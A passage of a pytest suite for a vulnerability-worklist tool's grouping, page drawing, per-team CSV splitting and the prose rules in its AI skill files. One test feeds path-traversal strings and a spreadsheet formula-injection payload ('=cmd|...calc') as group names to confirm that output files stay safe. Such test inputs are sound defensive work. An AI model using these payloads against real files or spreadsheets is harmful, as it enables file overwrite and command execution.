                      {"keyUnusable": True, "note": "why"}, {"readSize": {"records": 12, "pages": 1}}, {"rowsWritten": 12}):
            answer = poisoned(dict({k: v for k, v in full.items() if k != "rows"}, **shape), numbers)
            _, page = page_of(m, capsys, tmp_path, save(tmp_path, "bad.json", answer))
            check("...nor does an answer with no list (%s, numbers=%s)" % (sorted(shape)[0], numbers),
                  ("<script" in page, "&lt;script&gt;" in page), (False, True))


def test_an_input_with_no_list_is_not_drawn_as_one(m, monkeypatch, capsys, tmp_path):
    """Over the ceiling, an unusable key, counts only, and the summary printed beside a file hold no
    rows. Each is drawn as what it is. An empty table would read as "nothing to do"."""
    def drawn(payload):
        printed, page = page_of(m, capsys, tmp_path, save(tmp_path, "answer.json", payload))
        check("no list is drawn", ("wl-group" in page, "wl-rows" in page, printed["worklist"]["listInReport"]),
              (False, False, False))
        check("and the page says so, on a card too",
              ("There is no list in this report." in page, cards(page).get("in this report")), (True, "No list"))
        return page

    world(m, monkeypatch, small_fleet())
    with monkeypatch.context() as low:
        low.setattr(m, "LIST_MAX_RECORDS", 5)
        page = drawn(run(m, capsys, "--exposure", "kev", "--where", "Risk_Score >= Float 0"))
    check("over the ceiling: why, the exact count, and the commands that narrow it",
          ("More records match than one run may read" in page, cards(page)["records match"], cards(page)["most one run reads"],
           page.count("<li><code>worklist --exposure kev")), (True, "10", "5", 2))
    check("...which keep the filter, as text", "--where &quot;Risk_Score &gt;= Float 0&quot;" in page, True)
    check("...and the other keys' coverage", table_after(page, "How many matching records carry each owner field")[1],
          ["Owner_Manager", "10", "not counted"])

    world(m, monkeypatch, [asset(i, dept="Finance", owner="user%02d" % i) for i in range(6)])
    page = drawn(run(m, capsys, "--exposure", "kev", "--by", "manager"))
    check("an unusable key: why, and what the other keys cover",
          ("No matching record carries the field to group by" in page,
           table_after(page, "How many matching records carry each owner field")),
          (True, [["Owner_Manager", "0", "6"], ["Owner_Department", "6", "not counted"], ["Owner_Name", "6", "not counted"]]))

    world(m, monkeypatch, small_fleet())
    page = drawn(run(m, capsys, "--exposure", "kev", "--count-only"))
    check("counts only: says no record was read, and how big the read would be",
          ("Counts only: no record was read" in page, "12 records in 1 pages" in page), (True, True))

    world(m, monkeypatch, overlapping_fleet(owners=60))
    page = drawn(run(m, capsys, "--exposure", "kev", "--by", "owner", "--json-out", str(tmp_path / "full.json")))
    check("the summary printed beside a file: says it holds no rows, and which file does",
          ("It holds no rows" in page, "--json-out" in page), (True, True))
    check("...and that its group table is not every group",
          ("20 more groups are in the file" in page, len(table_after(page, "Groups in the summary"))), (True, 40))

    world(m, monkeypatch, [asset(i, dept="Finance", kev=0) for i in range(5)])
    src = tmp_path / "none.json"
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    printed, page = page_of(m, capsys, tmp_path, src)
    check("nothing matching is a whole answer, with a zero that was counted",
          ("<strong>Nothing matches.</strong>" in page, cards(page)["records match"], cards(page)["is the list whole"],
           "wl-group" in page, "callout unstable" in page), (True, "0", "Whole", False, False))
    check("...and is not the no-list page", ("There is no list in this report." in page, printed["worklist"]["listInReport"]),
          (False, True))


def test_the_page_prints_what_the_file_holds(m, monkeypatch, capsys, tmp_path):
    """Findings and recommendations are the ones made when the list was, from the raw record. The
    page does not work them out again, and it does not quietly drop a row it has no group for."""
    world(m, monkeypatch, small_fleet())
    src = tmp_path / "wl.json"
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    full = json.loads(src.read_text(encoding="utf-8"))
    check("the rows carry what _asset_profile said", full["rows"][0]["findings"][0][:8], "Carries ")
    full["rows"][0]["findings"] = ["A finding only this file holds."]
    full["rows"][0]["recommendations"] = ["An action only this file holds.", "And a second."]
    del full["rows"][1]["findings"]
    full["rows"][1]["recommendations"] = []
    full["rows"][2]["group"] = "Ghost Team"
    _, page = page_of(m, capsys, tmp_path, save(tmp_path, "edited.json", full), detail=True)
    by_name = sections(page)

    check("a row's findings and actions are printed as the file holds them",
          ("<li>A finding only this file holds.</li>" in by_name["Finance"],
           "<ol class='recs'><li>An action only this file holds.</li><li>And a second.</li></ol>" in by_name["Finance"]),
          (True, True))
    check("...and not derived again from the row", by_name["Finance"].count("known-exploited vulnerabilities (CISA KEV) —"), 1)
    check("a row with none says so, and one whose file never had them says that",
          ("<p>Not in this input.</p>" in by_name["Finance"], "<p>None for this record.</p>" in by_name["Finance"]),
          (True, True))
    check("a row whose group the file's table does not list is still drawn", len(record_cells(by_name["Ghost Team"])), 1)
    check("...under a heading that says the table does not account for it",
          (re.search(r"<span class='sub'>(.*?)</span>", by_name["Ghost Team"]).group(1),
           table_after(page, "Groups, largest first")[-1]),
          ("1 rows in this file", ["5", "Ghost Team", "1", "12", "not stated: this group is not in the group table of this file"]))
    check("a group holding fewer rows than its table says is told so",
          "This file lists 3 rows for this group, where its group table says 4." in by_name["Finance"], True)

    cut = dict(full, rows=[dict(r, KEV=["CVE-%d" % i for i in range(30)]) for r in full["rows"][:1]])
    _, page = page_of(m, capsys, tmp_path, save(tmp_path, "long.json", cut))
    cell = record_cells(sections(page)["Finance"])[0][-1]
    check("a long CVE list is cut on the page, and says how many more there are",
          (cell.count("CVE-"), cell.endswith("and %d more" % (30 - m.WORKLIST_PAGE_LIST_MAX))),
          (m.WORKLIST_PAGE_LIST_MAX, True))
    # Three, and the cell says so in full. At eight, a live list of critical vulnerabilities printed
    # four records to a page, because half its records carry more than eight ids.
    check("...at three ids, with the rest counted", cell, "CVE-0; CVE-1; CVE-2 and 27 more")
    _, page = page_of(m, capsys, tmp_path, save(tmp_path, "long.json", cut), detail=True)
    check("...and the same with --detail, so a record's cells never differ between the two forms",
          record_cells(sections(page)["Finance"])[0][-1], cell)
    short = dict(full, rows=[dict(r, KEV=["CVE-0", "CVE-1", "CVE-2"]) for r in full["rows"][:1]])
    _, page = page_of(m, capsys, tmp_path, save(tmp_path, "three.json", short))
    check("a list of exactly three is printed whole, with nothing said to be left out",
          record_cells(sections(page)["Finance"])[0][-1], "CVE-0; CVE-1; CVE-2")


def test_the_worklist_layout_touches_no_other_report(m, monkeypatch, capsys, tmp_path):
    """Every rule the layout added is scoped to .wl and sets no colour, and only a worklist emits
    .wl, so no other report and no theme check can change (design/report-themes.md)."""
    with open(os.path.join(m._assets_dir(), "report-base.css"), encoding="utf-8") as f:
        css = f.read()
    start = css.index("/* ---- Owner worklist")
    block = re.sub(r"/\*.*?\*/", "", css[start:], flags=re.S)
    rules = re.findall(r"([^{}]+)\{([^{}]*)\}", block)
    check("the block has rules", len(rules) > 10, True)
    check("every selector is scoped to .wl",
          [s.strip() for sel, _ in rules for s in sel.split(",") if not s.strip().startswith(".wl ")], [])
    check("no rule sets a colour or a background, so no contrast pair is added or escaped",
          [sel.strip() for sel, body in rules if re.search(r"(?<![-\w])(?:color|fill|background(?:-color)?)\s*:", body)], [])
    check("the pairs a theme is checked against are the ones the stylesheet had without it",
          m.theme_contrast_pairs(css), m.theme_contrast_pairs(css[:start]))
    check("nothing after the block is unscoped", css[start:].count("@"), 0)

    world(m, monkeypatch, small_fleet())
    src = tmp_path / "wl.json"
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    _, page = page_of(m, capsys, tmp_path, src)
    check("a worklist is inside .wl", (page.count("<div class='wl'>"), "wl-group" in page), (1, True))
    check("it writes no style attribute, so no colour sits outside the theme checks",
          re.findall(r"\sstyle\s*=", page), [])

    asset_profile = {"type": "asset", "identity": {"assetName": "H1"}, "risk": {"score": 1.0, "level": "1-low"}}
    for name, payload in (("rows", {"table": "asset", "totalRecords": 1, "shown": 1,
                                    "rows": [{"Asset_Name": "H1", "group": "Finance"}]}),
                          ("groups", {"table": "asset", "by": "Owner_Department", "total": 1,
                                      "groups": [{"value": "Finance", "count": 1}]}),
                          ("profile", asset_profile)):
        printed, page = page_of(m, capsys, tmp_path, save(tmp_path, name + ".json", payload), name + ".html")
        check("a %s report emits no worklist markup" % name,
              ("class='wl" in page, "wl-" in page, "worklist" in printed), (False, False, False))


# --- Phase 2: one spreadsheet per group (--split-dir). The flag did not exist before, so each
# --- test below failed against the code before it.


def split_files(folder):
    """{file name: its rows, header first} for everything in a split folder."""
    return {name: csv_rows(os.path.join(str(folder), name)) for name in sorted(os.listdir(str(folder)))}


def refused(m, monkeypatch, capsys, *argv):
    """Run the verb through main(), as the command line does: (exit code, what it said)."""
    monkeypatch.setattr(sys, "argv", ["meridian.py", "worklist", "--exposure", "kev", *argv])
    capsys.readouterr()
    with pytest.raises(SystemExit) as e:
        m.main()
    return e.value.code, capsys.readouterr().err


def test_split_dir_writes_one_file_per_group_and_an_index(m, monkeypatch, capsys, tmp_path):
    """A single sheet handed to every team shows each team everyone else's exposure. Split, each
    file holds one group, and every row in it still says what list it came from."""
    api = world(m, monkeypatch, small_fleet())
    folder, single = tmp_path / "teams", tmp_path / "all.csv"
    env = run(m, capsys, "--exposure", "kev", "--split-dir", str(folder), "--out", str(single),
              "--json-out", str(tmp_path / "all.json"))
    files = split_files(folder)
    whole = csv_rows(single)

    check("one file per group, numbered in the list's order, and the index",
          list(files), ["001-Finance.csv", "002-Legal.csv", "003-Not reported as written by the source.csv",
                        "004-Not reported.csv", "index.csv"])
    groups = {k: v for k, v in files.items() if k != "index.csv"}
    check("every file has the single spreadsheet's header", {tuple(v[0]) for v in groups.values()}, {tuple(whole[0])})
    check("each file holds one group, and all of it",
          [(sorted({r[0] for r in v[1:]}), len(v) - 1) for v in groups.values()],
          [(["Finance"], 4), (["Legal"], 2), (["Not reported (as written by the source)"], 1), ([NOT_REPORTED], 5)])
    check("together they are exactly the rows of the single spreadsheet",
          sorted(tuple(r) for v in groups.values() for r in v[1:]), sorted(tuple(r) for r in whole[1:]))
    check("so every row still says its group's size, the matched total and that the list was whole",
          {(r[1], r[2], r[3]) for r in groups["001-Finance.csv"][1:]}, {("4", "12", "yes")})
    check("no cell of any file is blank",
          [(name, i) for name, v in files.items() for i, r in enumerate(v) for c in r if c == ""], [])
    check("the index names each file with its group, its size and whether it is whole", files["index.csv"],
          [m.WORKLIST_SPLIT_INDEX_COLUMNS] + [
              [name, group, size, "12", "yes", "yes", "a known-exploited vulnerability (CISA KEV)", "Owner_Department",
               "Data as of 2026-01-01 00:00 UTC (latest Meridian rebuild)"]
              for name, group, size in (("001-Finance.csv", "Finance", "4"), ("002-Legal.csv", "Legal", "2"),
                                        ("003-Not reported as written by the source.csv",
                                         "Not reported (as written by the source)", "1"),
                                        ("004-Not reported.csv", NOT_REPORTED, "5"))])
    check("what is printed says where they went, and has no rows",
          (env["split"]["dir"], env["split"]["files"], env["split"]["index"], "rows" in env, env["rowsWritten"]),
          (os.path.abspath(str(folder)), 4, os.path.join(os.path.abspath(str(folder)), "index.csv"), False, 12))
    check("one read fed the folder, the spreadsheet and the file for `report`", len(record_pages(api)), 1)

    # Alone, it still keeps the rows out of what is printed, and creates a folder that is not there.
    world(m, monkeypatch, overlapping_fleet(owners=60))
    env = run(m, capsys, "--exposure", "kev", "--by", "owner", "--split-dir", str(tmp_path / "people"))
    names = sorted(os.listdir(str(tmp_path / "people")))
    check("sixty people, sixty files and an index", (len(names), names[0], names[-1], env["split"]["files"]),
          (61, "001-user00.csv", "index.csv", 60))
    check("the rows are not printed", ("rows" in env, env["rowsWritten"]), (False, 300))
    check("and no file name is: under --by owner each one is a person's name",
          [n for n in names if n != "index.csv" and n in json.dumps(env)], [])


def test_split_dir_must_be_empty_or_new(m, monkeypatch, capsys, tmp_path):
    """One folder is one run. A file left by an earlier run, for a group that no longer exists,
    would sit beside this run's files and be handed over as today's. Nothing is deleted to make
    room, and the refusal comes before anything is asked of the stack."""
    api = world(m, monkeypatch, small_fleet())
    used = tmp_path / "used"
    used.mkdir()
    (used / "007-Old Team.csv").write_text("group,Asset_Name\nOld Team,host-from-an-earlier-run\n", encoding="utf-8")
    code, err = refused(m, monkeypatch, capsys, "--split-dir", str(used))
    check("a folder that holds a file is refused, under its own flag",
          (code, "--split-dir" in err, "already holds 1 file" in err, "Nothing was deleted" in err), (2, True, True, True))
    check("...and is left exactly as it was", (os.listdir(str(used)), (used / "007-Old Team.csv").read_text(encoding="utf-8")),
          (["007-Old Team.csv"], "group,Asset_Name\nOld Team,host-from-an-earlier-run\n"))

    notes = tmp_path / "notes"
    notes.mkdir()
    (notes / "readme.txt").write_text("mine", encoding="utf-8")
    (tmp_path / "afile").write_text("x", encoding="utf-8")
    (tmp_path / "nested").mkdir()
    (tmp_path / "nested" / "inner").mkdir()
    for target, why in ((notes, "already holds"), (tmp_path / "afile", "is a file"), (tmp_path / "nested", "already holds"),
                        (tmp_path / "nowhere" / "teams", "does not exist"),
                        (os.path.join(m.CFG_DIR, "teams"), "saved stack tokens")):
        code, err = refused(m, monkeypatch, capsys, "--split-dir", str(target))
        check("refused: %s" % os.path.basename(str(target)), (code, why in err, "--split-dir" in err), (2, True, True))
    check("nothing was written beside any of them",
          (os.listdir(str(notes)), os.path.exists(os.path.join(m.CFG_DIR, "teams")), os.path.exists(str(tmp_path / "nowhere"))),
          (["readme.txt"], False, False))
    check("no request was made for any of them", api.calls, [])

    empty = tmp_path / "empty"
    empty.mkdir()
    env = run(m, capsys, "--exposure", "kev", "--split-dir", str(empty))
    check("an empty folder that already exists is fine", (env["split"]["files"], len(os.listdir(str(empty)))), (4, 5))
    code, err = refused(m, monkeypatch, capsys, "--split-dir", str(empty))
    check("...once, since it then holds a run", (code, "already holds 5 files" in err), (2, True))

    skill = tmp_path / "skill"
    skill.mkdir()
    monkeypatch.setattr(m, "INSTALL_REAL", os.path.realpath(str(skill)))
    monkeypatch.setattr(m, "INSTALL_DIR", str(skill))
    monkeypatch.setattr(sys, "argv", ["meridian.py", "worklist", "--exposure", "kev", "--split-dir", str(skill / "teams")])
    capsys.readouterr()
    m.main()
    err = capsys.readouterr().err
    check("a folder inside the skill folder is warned about, under its own flag",
          ("inside the skill folder" in err, "--split-dir" in err), (True, True))


def test_split_file_names_cannot_leave_the_folder_or_collide(m, monkeypatch, capsys, tmp_path):
    """A group's name is the customer's text and becomes part of a path. Whatever it holds, every
    file lands directly in the folder, under a name of its own, and the index keeps the real name."""
    labels = ["..\\..\\evil", "../../etc/passwd", "CON", "R&D", "R D", "a/b:c*d?e\"f<g>h|i", "...", "=cmd|' /C calc'!A0",
              "Finanças", "x" * 200, " lead.and.trail. ", "nul.txt", "日本", "tab\there"]
    recs = [asset(i, dept=labels[i % len(labels)]) for i in range(len(labels) * 2)]
    world(m, monkeypatch, recs)
    folder = tmp_path / "teams"
    env = run(m, capsys, "--exposure", "kev", "--split-dir", str(folder))
    names = sorted(os.listdir(str(folder)))
    groups = [n for n in names if n != "index.csv"]

    check("one file per group, and nothing else anywhere", (len(groups), env["split"]["files"], sorted(os.listdir(str(tmp_path)))),
          (len(labels), len(labels), ["cfg", "teams"]))
    check("every entry is a file directly in the folder", [n for n in names if not os.path.isfile(os.path.join(str(folder), n))], [])
    check("every name is a number, a dash, and at most sixty safe characters",
          [n for n in groups if not re.fullmatch(r"\d{3}-[^\W_]([\w .-]{0,58}[^\W_])?\.csv", n)], [])
    check("no name carries a character a path or a shell could use", [n for n in groups if re.search(r"[\\/:*?\"<>|=&'!\t]", n)], [])
    check("two names that reduce to the same words are still two files",
          sorted(n[4:] for n in groups if n[4:] == "R D.csv"), ["R D.csv", "R D.csv"])
    check("a name with nothing left is still a file", [n[4:] for n in groups if n.endswith("-group.csv")], ["group.csv"])
    check("the long one is cut", max(len(n) for n in groups), 4 + m.WORKLIST_SPLIT_LABEL_MAX + 4)
    check("letters that are not ASCII are kept", sorted(n[4:] for n in groups if not n.isascii()),
          ["Finanças.csv", "日本.csv"])
    index = csv_rows(folder / "index.csv")
    check("the index holds each group's name exactly, with a formula made text",
          sorted(r[1] for r in index[1:]), sorted("'" + l if l.startswith("=") else l.strip() for l in labels))
    check("...against the file that holds it", [r[0] for r in index[1:]], groups)
    for r in index[1:]:
        rows = csv_rows(folder / r[0])
        check("the file %s holds that group and no other" % r[0][:3], ({x[0] for x in rows[1:]}, len(rows) - 1), ({r[1]}, 2))


def test_a_short_list_split_says_so_in_every_file(m, monkeypatch, capsys, tmp_path):
    """A short list is still written, and no file of it can be read as a finished one."""
    world(m, monkeypatch, tied_fleet(owners=6), overlap=5)
    folder = tmp_path / "teams"
    env = run(m, capsys, "--exposure", "kev", "--split-dir", str(folder))
    files = split_files(folder)
    check("the list is short, and was still split", (env["complete"], env["recordsNotRead"], env["split"]["files"]), (False, 5, 2))
    check("every row of every file says the list is short",
          {r[3] for name, v in files.items() if name != "index.csv" for r in v[1:]}, {"no (5 of 300 matching records not read)"})
    check("the index says it of the list, and which group is short by its own count",
          [(r[1], r[2], r[4], r[5]) for r in files["index.csv"][1:]],
          [("Tie Team", "195", "no (5 of 300 matching records not read)", "no: 5 missing"),
           ("Engineering", "100", "no (5 of 300 matching records not read)", "yes, by its own count")])

    world(m, monkeypatch, tied_fleet(), overlap=5)
    run(m, capsys, "--exposure", "kev", "--by", "owner", "--split-dir", str(tmp_path / "people"))
    index = csv_rows(tmp_path / "people" / "index.csv")
    check("with no count of its own, every group says at least", {r[5][:12] for r in index[1:]}, {"no: at least"})


def test_an_answer_with_no_list_writes_no_folder(m, monkeypatch, capsys, tmp_path):
    """Over the ceiling, an unusable key and --count-only build no list, so there is nothing to
    split. The folder is named as not written, and is not created."""
    world(m, monkeypatch, small_fleet())
    folder = tmp_path / "teams"
    with monkeypatch.context() as low:
        low.setattr(m, "LIST_MAX_RECORDS", 5)
        out = run(m, capsys, "--exposure", "kev", "--split-dir", str(folder), "--out", str(tmp_path / "wl.csv"))
    check("over the ceiling: the folder and the file are named as not written",
          (out["overCeiling"], sorted(out["filesNotWritten"]), "split" in out),
          (True, sorted([os.path.abspath(str(folder)), os.path.abspath(str(tmp_path / "wl.csv"))]), False))
    check("...in words", "to the file or the folder named" in out["filesNotWrittenNote"], True)
    out = run(m, capsys, "--exposure", "kev", "--count-only", "--split-dir", str(folder))
    check("--count-only: the same, for the folder alone",
          (out["filesNotWritten"], "to the folder named" in out["filesNotWrittenNote"], "staleFiles" in out),
          ([os.path.abspath(str(folder))], True, False))
    check("no folder was made for either", folder.exists(), False)

    world(m, monkeypatch, [asset(i, dept="Finance", kev=0) for i in range(5)])
    env = run(m, capsys, "--exposure", "kev", "--split-dir", str(folder))
    check("nothing matching is a whole answer: an index with its header and no group file",
          (env["matched"], env["complete"], env["split"]["files"], split_files(folder)),
          (0, True, 0, {"index.csv": [m.WORKLIST_SPLIT_INDEX_COLUMNS]}))


def test_a_split_that_fails_leaves_nothing_behind(m, monkeypatch, capsys, tmp_path):
    """Part of a set of team files, with no index, is what must not be left where someone will find
    it. A write that fails takes back the files this run wrote, and the other outputs are not
    written either."""
    world(m, monkeypatch, small_fleet())
    real, seen = m.write_csv_file, []

    def failing(path, cols, flat):
        seen.append(os.path.basename(path))
        if len(seen) == 3:
            raise OSError("disk full")
        real(path, cols, flat)

    monkeypatch.setattr(m, "write_csv_file", failing)
    folder, empty = tmp_path / "teams", tmp_path / "empty"
    empty.mkdir()
    for target in (folder, empty):
        del seen[:]
        with pytest.raises(OSError):
            run(m, capsys, "--exposure", "kev", "--split-dir", str(target), "--out", str(tmp_path / "all.csv"),
                "--json-out", str(tmp_path / "all.json"))
        check("two files were written before the third failed", seen[:2], ["001-Finance.csv", "002-Legal.csv"])
    check("a folder the run made is gone, and one it was given is empty again",
          (folder.exists(), os.listdir(str(empty))), (False, []))
    check("the spreadsheet and the file for `report` were not written either",
          sorted(p for p in os.listdir(str(tmp_path)) if p.startswith("all.")), [])

    # The folder is looked at again when the files are written, not only before the read.
    monkeypatch.setattr(m, "write_csv_file", real)
    late = tmp_path / "late"
    real_records = m.worklist_records

    def racing(*a, **k):
        out = real_records(*a, **k)
        late.mkdir()
        (late / "someone-elses.txt").write_text("x", encoding="utf-8")
        return out

    monkeypatch.setattr(m, "worklist_records", racing)
    with pytest.raises(RuntimeError) as e:
        run(m, capsys, "--exposure", "kev", "--split-dir", str(late))
    check("a folder that filled up during the read is still refused, and left alone",
          ("already holds" in str(e.value), os.listdir(str(late))), (True, ["someone-elses.txt"]))


def test_a_record_is_one_row_unless_detail_is_asked_for(m, monkeypatch, capsys, tmp_path):
    """Printed under every record, findings and actions made one live list 169 pages for 282
    records. So a record is one row, each group says where the rest is, and `report --detail`
    prints it. The fields are the same cells either way."""
    world(m, monkeypatch, small_fleet())
    src = tmp_path / "wl.json"
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    plain_out, plain = page_of(m, capsys, tmp_path, src)
    full_out, full = page_of(m, capsys, tmp_path, src, "detail.html", detail=True)

    check("one row per record, and no finding or action on the page",
          (plain.count("<tr class='wl-rec'>"), full.count("<tr") - plain.count("<tr"), "wl-why" in plain,
           "Carries 1 known-exploited" in plain, "then re-scan to confirm closure" in plain, "<ol class='recs'>" in plain),
          (12, 12, False, False, False, False))
    check("the summary says where they are, and how to print them",
          ("in the <code>findings</code> and <code>recommendations</code> columns" in plain,
           "<code>report --detail</code> prints them under each record" in plain), (True, True))
    check("every group says it too, since a page gets split off",
          [("findings and recommended actions are in the spreadsheet of this list" in s) for s in sections(plain).values()],
          [True] * 4)
    check("with --detail every record has both, as the file holds them",
          (full.count("<tr class='wl-why'>"), full.count("<ul class='insights'><li>Carries 1 known-exploited"),
           full.count("<ol class='recs'><li>Patch the 1 known-exploited")), (12, 12, 12))
    check("...and says nothing about looking elsewhere for them",
          ("in the spreadsheet of this list" in full, "report --detail" in full), (False, False))
    check("the fields of every record are the same cells in both forms",
          [record_cells(s) for s in sections(plain).values()], [record_cells(s) for s in sections(full).values()])
    check("everything about whether the list is whole is the same in both",
          (cards(plain), table_after(plain, "Groups, largest first"), table_after(plain, "How it adds up")),
          (cards(full), table_after(full, "Groups, largest first"), table_after(full, "How it adds up")))
    check("what is printed beside the file says which form it is",
          (plain_out["worklist"]["detail"], full_out["worklist"]["detail"]), (False, True))

    # A short list is short in both forms.
    world(m, monkeypatch, tied_fleet(owners=6), overlap=5)
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    for detail in (False, True):
        _, page = page_of(m, capsys, tmp_path, src, detail=detail)
        check("a short list says so in both forms (detail=%s)" % detail,
              ("<strong>This list is not whole.</strong>" in page, page.count("This group may be missing records."),
               cards(page)["is the list whole"]), (True, 1, "Short by 5"))

    # The flag belongs to a worklist. On anything else it is refused, not ignored.
    other = save(tmp_path, "rows.json", {"table": "asset", "totalRecords": 1, "shown": 1, "rows": [{"Asset_Name": "H1"}]})
    a = m.build_parser().parse_args(["report", "--input", str(other), "--html", "--out", str(tmp_path / "o.html"), "--detail"])
    capsys.readouterr()
    with pytest.raises(SystemExit) as e:
        a.func(a)
    err = capsys.readouterr().err
    check("--detail on another report is refused by name, and nothing is written",
          (e.value.code, "--detail" in err, "not a worklist" in err, os.path.exists(str(tmp_path / "o.html"))),
          (2, True, True, False))
    profile = {"type": "asset", "identity": {"assetName": "H1"}, "risk": {"score": 1.0, "level": "1-low"}}
    pair = [str(save(tmp_path, "p%d.json" % i, profile)) for i in (1, 2)]
    a = m.build_parser().parse_args(["report", "--input", *pair, "--html", "--out", str(tmp_path / "o.html"), "--detail"])
    with pytest.raises(SystemExit) as e:
        a.func(a)
    check("...and so it is with several inputs, which are never a worklist",
          (e.value.code, "not a worklist" in capsys.readouterr().err, os.path.exists(str(tmp_path / "o.html"))),
          (2, True, False))
    world(m, monkeypatch, small_fleet())
    answer = save(tmp_path, "count.json", run(m, capsys, "--exposure", "kev", "--count-only"))
    printed, page = page_of(m, capsys, tmp_path, answer, detail=True)
    check("on an answer with no list there is nothing to add, and it is still drawn as no list",
          ("There is no list in this report." in page, "detail" in printed["worklist"]), (True, False))


# --- Phase 3: routing. SKILL.md and references/worklist.md are prose the model follows, so no
# --- behaviour test can notice a rule being dropped from them. Each fragment below was removed
# --- from its file in turn, and this test failed every time.

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

# What SKILL.md has to say: the question reaches the verb, and the model is sent to the rules
# before it runs it. The rules themselves are in the reference, since they matter only in a session
# that asks this question.
WORKLIST_ROUTE = [
    ("the verb table routes the question", '"**whose** are these" / a remediation worklist'),
    ("...in the words a user says", '"by owner", "by team", "for each department or manager"'),
    ("...for the three exposures", "KEV, critical or top-risk assets"),
    ("...to the verb, and to the rules before it is run",
     "`meridian.py worklist` — **read [references/worklist.md](references/worklist.md) before running it**"),
    ("the reference list names the file and when to read it",
     "- [references/worklist.md](references/worklist.md): the rules for `worklist`, and for drawing its file "
     "with `report`. Read before running either."),
]

# What the reference has to say. Each is a way the list is wrong in someone's hands if it is not said.
WORKLIST_RULES = [
    ("it is read before the verb is run", "Read this before running `worklist`, and before drawing its file with `report`"),
    ("three exposures and no free-form one", "**`--exposure` is `kev`, `critical` or `risk`, and nothing else.**"),
    ("a missing control goes to its own verb", "For assets missing a control use `controls --missing`"),
    ("any other filter is said not to be grouped by owner", "say it is not grouped by owner"),
    ("a multi-valued key is refused", "A multi-valued field is refused."),
    ("one run feeds every file", "**One run feeds every file.**"),
    ("it can take minutes, and the size comes first", "run `--count-only` first and say what it found"),
    ("three numbers go with any list",
     "how many records match (`matched`), how many are in \"Not reported\" (`notReported`), and whether the "
     "list is whole (`complete`)"),
    ("Not reported is those words", '**"Not reported" is those words.**'),
    ("...never no owner, unowned, unassigned or none", 'Never say "no owner", "unowned", "unassigned" or "none"'),
    ("...and it is null in the JSON", '`"group": null`'),
    ("a list that is not complete is never called the list", "**A list that is not `complete` is never called the list.**"),
    ("...and the count not read is said", "Say how many records could not be read (`recordsNotRead`) and give `completeReason`"),
    ("...and every group is at least its size", 'Every group is then "at least" its size'),
    ("...except one checked against its own count", "except a group with `complete: true`, which was checked against its own count"),
    ("read in full but unproven is not called short",
     "With `completeUnverified`, every record was read but the list is not shown to be whole: say that, not that it is short"),
    ("...and is re-run only for a rebuild", "Re-run only when the reason says a rebuild happened during the read"),
    ("over the ceiling there is no list", "**`overCeiling` means there is no list.**"),
    ("...and the rows are not got another way", "Do not get the rows another way"),
    ("an unusable key is answered with the others", "**`keyUnusable` is answered with the other keys.**"),
    ("...never with an empty list", "Never present an empty list."),
    ("with no HR system, where the fields come from is said",
     "`none_configured` means no HR system feeds this stack and they come from identity sources. Say so."),
    ("an HR state that could not be checked is not none",
     "`unknown` means it could not be checked. Say that, never that there is no HR system."),
    ("rows are records, not machines", "**Rows are records, not machines.**"),
    ("an owner is never chosen for the user", "**Never choose an owner for the user.**"),
    ("...nor a re-run made by a label unasked", "Do not re-run by one unasked"),
    ("...nor a label's value called the owner", "never describe those records as owned by a label's value"),
    ("two forms of one person are said, not merged", "`mixedLabelForms`: one person may appear as two groups, and they are not merged"),
    ("placeholder groups are what a source wrote", "`placeholderLabels`: groups such as \"Unknown\" are what a source wrote"),
    ("counts that disagree with the rows are said", "`coverageMismatch`: the stack's own counts disagree with the rows"),
    ("an unchecked Not reported is said", "`notReportedUnverified`: the size of \"Not reported\" could not be checked"),
    ("the rows are not pasted", "**Do not paste the rows.**"),
    ("...and the printed groups are not all of them", "the 40 largest plus \"Not reported\" (`groupsOmitted` counts the rest)"),
    ("a file that was not written is not this answer", "**A file that was not written is not this answer.**"),
    ("...and an earlier run's file is not handed over", "say it is not this list, and do not hand it over"),
    ("files never go in the skill folder", "Never the skill folder."),
    ("a split folder is new each run", "Give it a folder that is empty or does not exist yet, new for each run"),
    ("...and nothing is deleted to make room", "Anything else is refused and nothing is deleted"),
    ("split file names can be people's names", "**the file names are people's names**: say so before the folder is sent anywhere"),
    ("a record is one row on the page", "A record is one row."),
    ("--detail is what prints findings and actions",
     "**`report --detail` prints each record's findings and recommended actions under it**"),
    ("...and it is offered where a row does not say why", "Offer it for `--exposure risk`, where a row alone does not say why"),
    ("a PDF of a list that is not whole is named as one",
     "`worklist.complete: false` means the PDF holds a list that is not whole: say so when you name the file"),
    ("a PDF with no list is not called a worklist",
     "`worklist.listInReport: false` means the input had no rows and the PDF says there is no list, so do not call it a worklist"),
    ("nothing is remembered between runs", "**It remembers nothing.**"),
    ("nothing is sent", "**It sends nothing and opens no ticket.**"),
    ("nothing is merged", "**It does not merge records into machines, or two spellings into one person.**"),
    # From two fresh sessions that had only SKILL.md to go on (2026-11-30). Each is something one of
    # them had to guess, and the first is one where SKILL.md's own rule would have given a wrong answer.
    ("a read that was repaired is not called short", "**`duplicateRows` beside `complete: true` needs no caveat.**"),
    ("...because that rule is for list and top", "never say records are missing from a whole list"),
    ("risk is the top tier, not a top-N", "**`risk` is every record in Meridian's top risk tier, not a top-N per group.**"),
    ("several labels are named and the user is asked which", "name them and ask which one means the team responsible"),
    ("a large Not reported is said, with the other keys",
     '**When "Not reported" is a large share of the list, say so and give `keyCoverage`.**'),
    ("what was asked for is what is written", "**Write what was asked for, in one run.**"),
    ("...and a PDF nobody asked for is not drawn", "Do not draw a PDF nobody asked for."),
    ("the plain shape is the one for a worklist", "**This shape is the one to use for a worklist**"),
]


def _flat(*path):
    with open(os.path.join(ROOT, *path), encoding="utf-8") as f:
        return " ".join(f.read().split())


def test_worklist_routing(m, monkeypatch, capsys, tmp_path):
    """The question reaches `worklist`, the model is sent to its rules first, and the rules are there.

    Both directions, as test_controls_routing does it: the prose says what it has to, and every key
    and flag the prose names is one the code has. A renamed key would leave a rule pointing at
    nothing, and the model would improvise in exactly the answer the rule was written for."""
    skill, ref = _flat("SKILL.md"), _flat("references", "worklist.md")
    ceiling = m.LIST_MAX_RECORDS
    for why, frag in WORKLIST_ROUTE:
        check("SKILL.md still says: %s" % why, frag in skill, True)
    for why, frag in WORKLIST_RULES:
        check("worklist.md still says: %s" % why, frag in ref, True)

    import test_connect
